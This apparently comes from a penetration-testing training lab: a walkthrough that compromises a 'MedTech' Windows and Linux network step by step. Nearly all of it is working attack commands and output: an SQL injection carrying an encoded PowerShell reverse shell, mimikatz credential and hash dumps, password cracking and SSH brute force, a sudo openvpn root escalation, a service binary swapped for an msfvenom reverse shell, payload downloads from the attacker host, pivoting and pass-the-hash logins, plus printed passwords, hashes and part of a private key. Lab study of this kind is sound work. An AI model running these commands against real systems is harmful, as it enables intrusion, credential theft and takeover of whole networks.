##### Port scan for 3 hosts we can reach

`└─$ nmap -p- -sSCV 192.168.110.120  --min-rate 999`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 20:16:96:e2:45:b1:af:ff:32:d5:f1:8a:9b:30:16:f9 (RSA)
|   256 4b:8a:b0:72:e8:f2:a8:22:6b:f7:c2:13:e0:65:32:a7 (ECDSA)
|_  256 93:c7:17:73:93:5a:53:10:ea:bf:ff:75:6b:01:5d:4e (ED25519)
80/tcp open  http    WEBrick httpd 1.6.1 (Ruby 2.7.4 (2021-07-07))
|_http-title: PAW! (PWK Awesome Website)
|_http-server-header: WEBrick/1.6.1 (Ruby/2.7.4/2021-07-07)
```
`└─$ nmap -p- -sSCV 192.168.110.121  --min-rate 999`

```
PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: MedTech
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
5986/tcp  open  ssl/wsmans?
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=Cloudbase-Init WinRM
| Not valid before: 2026-11-25T14:02:12
|_Not valid after:  2036-11-23T14:02:12
|_ssl-date: TLS randomness does not represent time
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  msrpc         Microsoft Windows RPC
49692/tcp open  msrpc         Microsoft Windows RPC
```

`└─$ nmap -p- -sSCV 192.168.110.122  --min-rate 999`
```
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 28:03:18:6b:b4:22:46:00:b6:6f:c6:16:ff:49:c3:45 (ECDSA)
|_  256 ba:47:3f:68:f3:02:46:2e:e4:42:e2:df:57:ee:75:13 (ED25519)
1194/tcp open  openvpn?
```

##### Host 121
For 121, port 80, the login page of username vuln to SQLI , try xp_cmdshell

set the username field as :

`admin'; exec xp_cmdshell 'ping 192.168.45.213'; --`

test the command

```
─$ sudo tcpdump -i tun0 
16:37:31.662364 IP 192.168.110.121.http > 192.168.45.213.35692: Flags [.], ack 3786, win 8195, length 0
16:37:31.702001 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 7, length 40
16:37:31.702025 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 7, length 40
16:37:32.719902 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 8, length 40
16:37:32.719960 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 8, length 40
16:37:33.743344 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 9, length 40
16:37:33.743359 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 9, length 40
16:37:34.767268 IP 192.168.110.121 > 192.168.45.213: ICMP echo request, id 256, seq 10, length 40
16:37:34.767288 IP 192.168.45.213 > 192.168.110.121: ICMP echo reply, id 256, seq 10, length 40
```

then set rev shell payload

`admin'; exec xp_cmdshell 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMQAzACIALAA4ADgAMgAxACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=='; --`

`└─$ nc -nvlp 8821`
```
listening on [any] 8821 ...
connect to [192.168.45.213] from (UNKNOWN) [192.168.110.121] 53020
whoami
nt service\mssql$sqlexpress
PS C:\Windows\system32> 
```

//since we donot have rdp to the host, we have to upgrade the shell to interactive one, and use new version mimikattz. and ran it as admin
we use conptyshell,

on kali:
`stty raw -echo; (stty size; cat) | nc -lvnp 3001`

on target:

`./ConPtyShell.exe 192.168.45.203 8823`


`Start-Process powershell -Verb runAs`
```
mimikatz # privilege::debug
Privilege '20' OK

mimikatz # 'sekurlsa::logonpasswords


Authentication Id : 0 ; 131977 (00000000:00020389)
Session           : Service from 0
User Name         : joe
Domain            : MEDTECH
Logon Server      : DC01
Logon Time        : 12/1/2026 5:03:59 AM
SID               : S-1-5-21-976142013-3766213998-138799841-1106
        msv :
         [00000003] Primary
         * Username : joe
         * Domain   : MEDTECH
         * NTLM     : 08d7a47a6f9f66b97b1bae4178747494

hashcat -m 1000 hash ~/tools/rockyou.txt
08d7a47a6f9f66b97b1bae4178747494:Flowers1 

mimikatz # lsadump::sam
Domain : WEB02
SysKey : 15e1050a6b4a11f2c1ebe8aaa2a80fc5
Local SID : S-1-5-21-1364059446-3280107051-2039649012

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: b2c03054c306ac8fc5f9d188710b0168


RID  : 000003e8 (1000)
User : offsec
  Hash NTLM: 2892d26cdf84d7a70e2eb3b9f05c425e
```
Got 2 usernames and hash

```
PS C:\inetpub\wwwroot> cat web.config
server=localhost\SQLEXPRESS;
database=webapp;
uid=sa;
password=WhileChirpTuesday218
```
we got administrator hash, and we can set port forwarding here

`└─$ /usr/bin/chisel server -port 8002 --reverse`

`evil-winrm -i 192.168.149.121 -u Administrator -H 'b2c03054c306ac8fc5f9d188710b0168'`

 PS C:\temp> .\chisel.exe client 192.168.45.203:8002 R:socks

**Priv Escalate**

`PS C:\inetpub\wwwroot> whoami /priv`

```
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```
use potato to escalate
```
wget http://192.168.45.213/nc64.exe -o nc.exe
wget http://192.168.45.213/GodPotato-NET4.exe -o g.exe

use the recerse shell again to get the SYSTEM shell.
.\g.exe -cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMAAzACIALAA4ADgAMgAyACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=="
```

in Kali:

`└─$ nc -nvlp 8822 `
```
listening on [any] 8822 ...
connect to [192.168.45.213] from (UNKNOWN) [192.168.110.121] 53161
whoami
nt authority\system
```
More Enumerate

`PS C:\Windows\system32> net user`




##### host 11  FILES02

`─$ proxychains4 netexec smb  172.16.115.11 -u user.txt -p pass.txt`

```
SMB         172.16.115.11   445    FILES02          [+] medtech.com\joe:Flowers1 (Pwn3d!)
```

`─$ proxychains4 evil-winrm -i 172.16.115.11 -u joe -p 'Flowers1'`

```
PS C:\Users\joe> whoami /groups


Group Name                           Type             SID          Attributes
==================================== ================ ============ ===============================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators  
```


##### host 122

`└─$ hydra 192.168.110.122 -l offsec -P ~/tools/rockyou.txt ssh`

```
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-26 17:31:34
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://192.168.110.122:22/
[22][ssh] host: 192.168.110.122   login: offsec   password: password
1 of 1 target successfully completed, 1 valid password found
```

`ssh offsec@192.168.110.122`

```
User offsec may run the following commands on lab-pwk2-student-challenge1-122-vpn-246-060:
    (ALL : ALL) /usr/sbin/openvpn

sudo openvpn --dev null --script-security 2 --up '/bin/sh -s'
```

```
#id
uid=0(root) gid=0(root) groups=0(root)

#pwd
/home/mario/.ssh

#ls -la
total 24
drwx------ 2 mario mario 4096 Oct  3  2022 .
drwxr-x--- 4 mario mario 4096 Oct  6  2022 ..
-rw------- 1 mario mario 2590 Oct  3  2022 id_rsa
-rw-r--r-- 1 mario mario  563 Oct  3  2022 id_rsa.pub
-rw------- 1 mario mario  364 Oct  3  2022 known_hosts
-rw-r--r-- 1 mario mario  142 Oct  3  2022 known_hosts.old

#cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEAjLN+DmkrOuVaCR0MW27Iao0FXYThMkYc4yQo2iFK+DGRH6W2nRX1
jQgf9yok8Sobw0+4SKbarxb80v7PJaLp7V/7uBkT
```

##### host 14

`─$ proxychains4 ssh -i id_rsa mario@172.16.203.14`

got local

`sudo proxychains4 nmap -vvv -sT  3389 -Pn 172.16.163.11`
```
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE      REASON
135/tcp  open  msrpc        syn-ack
139/tcp  open  netbios-ssn  syn-ack
445/tcp  open  microsoft-ds syn-ack
5985/tcp open  wsman        syn-ack
5986/tcp open  wsmans       syn-ack
```

`└─$ sudo proxychains4  netexec smb 172.16.163.11 -u offsec -p 'password' --shares`
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:135  ...  OK
SMB         172.16.163.11   445    FILES02          [*] Windows Server 2022 Build 20348 x64 (name:FILES02) (domain:medtech.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9999  ...  172.16.163.11:445  ...  OK
SMB         172.16.163.11   445    FILES02          [-] medtech.com\offsec:password STATUS_LOGON_FAILURE 
```

##### host 11

`proxychains4 evil-winrm -i 172.16.149.11 -u joe -p Flowers1`

`Backup      goomba                       6872 Backup Completed. NTLM: 8e9e1516818ce4e54247e71e71b5f436`


`C:\Users\joe\Documents> whoami /priv`

```
SeImpersonatePrivilege      

* PS C:\Users\joe> whoami /groups
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.11:5985  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.11:5985  ...  OK


-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ===============================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators               Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
```
got user and root of 11

`* PS C:\Users\joe\documents> type fileMonitorBackup.log`
```
goomba                       6872 Backup Completed. NTLM: 8e9e1516818ce4e54247e71e71b5f436
daisy                        6872 Backup Completed. NTLM: abf36048c1cf88f5603381c5128feb8e
toad                         6872 Backup Completed. NTLM: 5be63a865b65349851c1f11a067a3068
wario                        6872 Backup Completed. NTLM: fdf36048c1cf88f5630381c5e38feb8e  Mushroom!
```

##### host 10

`─$ proxychains4 nmap -sT -p 445,139,5985,22,3389 172.16.222.10 -Pn`
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 09:44 -0500
Nmap scan report for 172.16.222.10 (172.16.222.10)
Host is up (0.00043s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

`└─$ proxychains4 netexec smb  172.16.222.10 -u wario -H 'fdf36048c1cf88f5630381c5e38feb8e'`
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.10:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.10:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.10:135  ...  OK
SMB         172.16.222.10   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:medtech.com) (signing:True) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.10:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.222.10:445  ...  OK
SMB         172.16.222.10   445    DC01             [+] medtech.com\wario:fdf36048c1cf88f5630381c5e38feb8e 
```

`$ proxychains4 evil-winrm -i  172.16.222.10 -u wario -H 'fdf36048c1cf88f5630381c5e38feb8e'`

##### 83 PWN

`proxychains4 evil-winrm -i  172.16.222.83 -u wario -p 'Mushroom!'`

winPeas
```
auditTracker(auditTracker)[C:\DevelopmentExecutables\auditTracker.exe] - Autoload - isDotNet
    File Permissions: Everyone [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles]
    Possible DLL Hijacking in binary folder: C:\DevelopmentExecutables (Everyone [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles])
```

`sc.exe start auditTracker`

` PS C:\DevelopmentExecutables> net user`
```
User accounts for \\

-------------------------------------------------------------------------------
Admin                    Administrator            cloudbase-init
DefaultAccount           ed                       Guest
offsec                   WDAGUtilityAccount
The command completed with one or more errors.

ÍÍÍÍÍÍÍÍÍÍ¹ Ever logged users
    MEDTECH\Administrator
    MEDTECH\yoshi
    MEDTECH\wario
    MEDTECH\joe
    FILES02\Administrator
    FILES02\cloudbase-init
```
replace the binary file
```
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.219 LPORT=4444 EXITFUNC=thread -f exe -o a.exe 

 PS C:\DevelopmentExecutables> wget http://192.168.45.219/a.exe -o auditTracker.exe

 PS C:\DevelopmentExecutables> sc.exe start auditTracker
```

`└─$ nc -nvlp 4444  `
```
listening on [any] 4444 ...
connect to [192.168.45.219] from (UNKNOWN) [192.168.222.121] 64959
Microsoft Windows [Version 10.0.22000.978]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system
```

##### 82 CLIENT01
  
`└─$ proxychains4 netexec smb  172.16.115.82 -u yoshi -p pass.txt`

```
SMB         172.16.115.82   445    CLIENT01         [+] medtech.com\yoshi:Mushroom! (Pwn3d!)

 PS C:\Users\yoshi> whoami /groups


-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ===============================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators    
```

##### hiost 12
``` 
PS C:\Users\joe\Documents> $ip = "172.16.115.12"
389,22,5985,3389 | ForEach-Object {
    $tcp = New-Object System.Net.Sockets.TcpClient
    if ($tcp.BeginConnect($ip, $_, $null, $null).AsyncWaitHandle.WaitOne(100, $false)) {
        Write-Host "[+] Port $_ is OPEN" -ForegroundColor Green
    }
    $tcp.Close()
}
 
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.115.11:5985  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.115.11:5985  ...  OK
[+] Port 5985 is OPEN
[+] Port 3389 is OPEN
```

`─$ sudo proxychains4 remmina   `

winpeas with out color
`REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1 `

`PS C:\temp> get-acl  .\backup.exe`

```
    Directory: C:\temp


Path       Owner                  Access
----       -----                  ------

PS C:\temp> copy .\backup.exe backup.bak
PS C:\temp> wget http://192.168.45.230/backup.exe -o  backup.exe
```

`PS C:\temp> net user ed`

```
User name                    ed
Full Name
Comment
User's comment
Country/region code          000 (System Default)

Local Group Memberships      *Users
Global Group memberships     *None
The command completed successfully.
```


##### host 13 PROD01

`└─$  proxychains4 netexec smb  172.16.115.13 -u leon -p 'rabbit:)'`

```
SMB         172.16.115.13   445    PROD01           [+] medtech.com\leon:rabbit:) (Pwn3d!)
```

`└─$ proxychains4 evil-winrm -i  172.16.115.13 -u leon -p 'rabbit:)'`

` PS C:\Users\leon> whoami /groups`
```

-----------------

Group Name                                     Type             SID                                         Attributes
============================================== ================ =========================================== ===============================================================
Everyone                                       Well-known group S-1-1-0                                     Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                                  Alias            S-1-5-32-545                                Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators   
```

##### host 10 DC01

`└─$ proxychains4 netexec smb  172.16.115.10 -u leon -p 'rabbit:)'`

```
SMB         172.16.115.10   445    DC01             [+] medtech.com\leon:rabbit:) (Pwn3d!)

PS C:\Users\leon\Documents> whoami /groups


-----------------

Group Name                                     Type             SID                                         Attributes
============================================== ================ =========================================== ===============================================================
Everyone                                       Well-known group S-1-1-0                                     Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                                  Alias            S-1-5-32-545                                Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access     Alias            S-1-5-32-554                                Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators       
```

`* PS C:\Users\Administrator\desktop> type credentials.txt web01: offsec/century62hisan51`


##### host 120 web01

```
 PS C:\temp> $ip = "192.168.115.120"
389,22,5985,3389 | ForEach-Object {
    $tcp = New-Object System.Net.Sockets.TcpClient
    if ($tcp.BeginConnect($ip, $_, $null, $null).AsyncWaitHandle.WaitOne(100, $false)) {
        Write-Host "[+] Port $_ is OPEN" -ForegroundColor Green
    }
    $tcp.Close()
}
 
[+] Port 22 is OPEN
```

`└─$ proxychains4 ssh offsec@192.168.115.120`

```
offsec@lab-pwk2-student-challenge1-120-web01-241-065:~$ id
uid=1000(offsec) gid=1000(offsec) groups=1000(offsec),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),108(netdev)
offsec@lab-pwk2-student-challenge1-120-web01-241-065:~$ sudo su
sudo: unable to resolve host lab-pwk2-student-challenge1-120-web01-241-065: Name or service not known
root@lab-pwk2-student-challenge1-120-web01-241-065:/home/offsec# 
```

##### lesson learned
-  xp_cmdshell for MSSQL to RCE
-  chisel dynamic port Fordw is not reliable, use inner Win port scan
-  winPeas no color
-  switch shell to interactive shell - ConPttyshell
